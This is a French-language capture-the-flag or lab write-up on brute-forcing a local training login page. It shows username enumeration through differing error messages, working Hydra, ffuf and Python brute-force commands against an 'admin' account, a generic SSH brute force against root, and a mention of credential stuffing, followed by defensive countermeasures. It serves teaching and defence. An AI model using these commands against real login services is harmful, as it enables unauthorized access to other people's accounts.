# Brute Force d'authentification

Challenge cible : **http://localhost:5007/** (Intranet). Wordlist fournie : `challenges/bruteforce/wordlist.txt` (154 mots de passe courants).

## Comment ça marche

Sans limite de tentatives, de délai, ni de verrouillage de compte, on peut tester automatiquement énormément de mots de passe pour un identifiant donné, jusqu'à tomber sur le bon. Si en plus le message d'erreur diffère selon que le compte existe ou non, on peut aussi énumérer les comptes valides avant même de bruteforcer le mot de passe.

## 1. Repérer la faille d'énumération

```bash
curl -s http://localhost:5007/ -d "username=admin" -d "password=x" | grep -o "Mot de passe incorrect\|Utilisateur inconnu"
curl -s http://localhost:5007/ -d "username=nexistepas" -d "password=x" | grep -o "Mot de passe incorrect\|Utilisateur inconnu"
```

Deux messages différents → le compte `admin` existe, confirmé.

## 2. Brute force avec Hydra

```bash
hydra -l admin -P challenges/bruteforce/wordlist.txt localhost -s 5007 http-post-form \
  "/:username=^USER^&password=^PASS^:Mot de passe incorrect"
```

- `^USER^` / `^PASS^` : remplacés par hydra à chaque essai.
- Le dernier champ (`Mot de passe incorrect`) dit à hydra **à quoi ressemble un échec** : tout essai qui NE contient PAS ce texte est considéré réussi.

## 3. Brute force avec ffuf

```bash
ffuf -u http://localhost:5007/ -w challenges/bruteforce/wordlist.txt:PASS \
  -X POST -d "username=admin&password=PASS" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -fr "Mot de passe incorrect"
```

`-fr` filtre (cache) les réponses contenant ce texte → ne restent affichées que les tentatives réussies.

## 4. Script Python simple (quand on veut comprendre ce que fait l'outil)

```python
import requests

URL = "http://localhost:5007/"
with open("challenges/bruteforce/wordlist.txt") as f:
    mots_de_passe = [l.strip() for l in f]

for pwd in mots_de_passe:
    r = requests.post(URL, data={"username": "admin", "password": pwd})
    if "Mot de passe incorrect" not in r.text:
        print("Trouvé:", pwd)
        break
```

## 5. Autres cas classiques (connaissances générales)

```bash
# Brute force SSH
hydra -l root -P wordlist.txt ssh://CIBLE

# Brute force formulaire avec jeton CSRF (il faut d'abord récupérer le jeton, requête par requête)
# -> souvent nécessaire d'écrire un script Python avec requests.Session()

# Credential stuffing : réutiliser des couples email:motdepasse fuités ailleurs
# (souvent bien plus efficace qu'un bruteforce "pur" car les gens réutilisent leurs mots de passe)
```

## À retenir pour se défendre

- Limiter le nombre de tentatives (rate limiting) par IP et par compte.
- Délai progressif ou verrouillage temporaire après N échecs.
- Message d'erreur **identique** que le compte existe ou non ("identifiants invalides").
- MFA (double authentification) : rend le bruteforce de mot de passe seul insuffisant.
- CAPTCHA après quelques échecs.
